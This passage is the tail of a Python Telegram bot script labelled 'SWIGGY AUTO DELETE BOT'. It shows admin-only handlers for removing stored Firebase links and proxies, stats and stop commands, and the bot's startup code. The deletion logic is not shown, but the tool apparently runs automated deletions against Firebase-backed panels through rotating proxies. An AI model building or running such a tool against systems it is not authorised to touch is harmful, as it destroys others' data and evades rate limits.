    update.message.reply_text(resp, parse_mode=ParseMode.MARKDOWN, reply_markup=proxy_menu_kb())
    return ConversationHandler.END

# ── WAIT: Remove Firebase index ───────────────
@admin_only
def recv_remove_fb(update: Update, ctx: CallbackContext):
    try:
        idx = int(update.message.text.strip()) - 1
        ok, msg = _fb_remove(idx)
        if ok:
            update.message.reply_text(f"✅ Removed: `{msg[:60]}`", parse_mode=ParseMode.MARKDOWN, reply_markup=firebase_menu_kb())
        else:
            update.message.reply_text(f"❌ {msg}", reply_markup=firebase_menu_kb())
    except ValueError:
        update.message.reply_text("❌ Valid number bhejo.", reply_markup=firebase_menu_kb())
    return ConversationHandler.END

# ── WAIT: Remove Proxy index ──────────────────
@admin_only
def recv_remove_proxy(update: Update, ctx: CallbackContext):
    try:
        idx = int(update.message.text.strip()) - 1
        ok, msg = _proxy_remove(idx)
        if ok:
            update.message.reply_text(f"✅ Removed: `{_mask(msg)}`", parse_mode=ParseMode.MARKDOWN, reply_markup=proxy_menu_kb())
        else:
            update.message.reply_text(f"❌ {msg}", reply_markup=proxy_menu_kb())
    except ValueError:
        update.message.reply_text("❌ Valid number bhejo.", reply_markup=proxy_menu_kb())
    return ConversationHandler.END

# ── Cancel ────────────────────────────────────
@admin_only
def cmd_cancel(update: Update, ctx: CallbackContext):
    _send_main(update, ctx, "❌ Cancelled.\n\n🏠 Main Menu:")
    return ConversationHandler.END

# ── Stats command ─────────────────────────────
@admin_only
def cmd_stats(update: Update, ctx: CallbackContext):
    with _lock:
        txt = stats_text()
    update.message.reply_text(txt, parse_mode=ParseMode.MARKDOWN, reply_markup=main_menu_kb())

# ── Stop command ──────────────────────────────
@admin_only
def cmd_stop(update: Update, ctx: CallbackContext):
    _stop_event.set()
    with _lock:
        _state["running"] = False
    update.message.reply_text("⏹ *Stopped!*", parse_mode=ParseMode.MARKDOWN, reply_markup=main_menu_kb())

# ═══════════════════════════════════════════════
#  MAIN
# ═══════════════════════════════════════════════
def main():
    if BOT_TOKEN == "YOUR_BOT_TOKEN_HERE":
        print("ERROR: BOT_TOKEN set karo script mein!")
        sys.exit(1)
    if ADMIN_IDS == [123456789]:
        print("WARNING: ADMIN_IDS mein apna Telegram ID daalo!")

    _load_data()
    log.info(f"Bot starting... Panels: {len(_state['panels'])}, Proxies: {len(_state['proxies'])}")

    updater = Updater(token=BOT_TOKEN, use_context=True)
    dp = updater.dispatcher

    conv = ConversationHandler(
        entry_points=[
            CommandHandler("start", cmd_start),
            CallbackQueryHandler(callback_handler),
        ],
        states={
            WAIT_FB_LINK:         [
                MessageHandler(Filters.text & ~Filters.command, recv_fb_link),
                CallbackQueryHandler(callback_handler),
            ],
            WAIT_FB_FILE:         [
                MessageHandler(Filters.document, recv_fb_file),
                CallbackQueryHandler(callback_handler),
            ],
            WAIT_PROXY:           [
                MessageHandler(Filters.text & ~Filters.command, recv_proxy),
                CallbackQueryHandler(callback_handler),
            ],
            WAIT_REMOVE_FB_IDX:   [
                MessageHandler(Filters.text & ~Filters.command, recv_remove_fb),
                CallbackQueryHandler(callback_handler),
            ],
            WAIT_REMOVE_PROXY_IDX:[
                MessageHandler(Filters.text & ~Filters.command, recv_remove_proxy),
                CallbackQueryHandler(callback_handler),
            ],
        },
        fallbacks=[
            CommandHandler("cancel", cmd_cancel),
            CommandHandler("start",  cmd_start),
        ],
        allow_reentry=True,
        per_chat=True,
    )

    dp.add_handler(conv)
    dp.add_handler(CommandHandler("stats", cmd_stats))
    dp.add_handler(CommandHandler("stop",  cmd_stop))

    print("╔══════════════════════════════════════════╗")
    print("║  SWIGGY AUTO DELETE BOT — Running!       ║")
    print(f"║  Panels: {len(_state['panels']):<4}  Proxies: {len(_state['proxies']):<4}            ║")
    print("║  Commands: /start /stats /stop           ║")
    print("╚══════════════════════════════════════════╝")

    updater.start_polling()
    updater.idle()

if __name__ == "__main__":
    main()
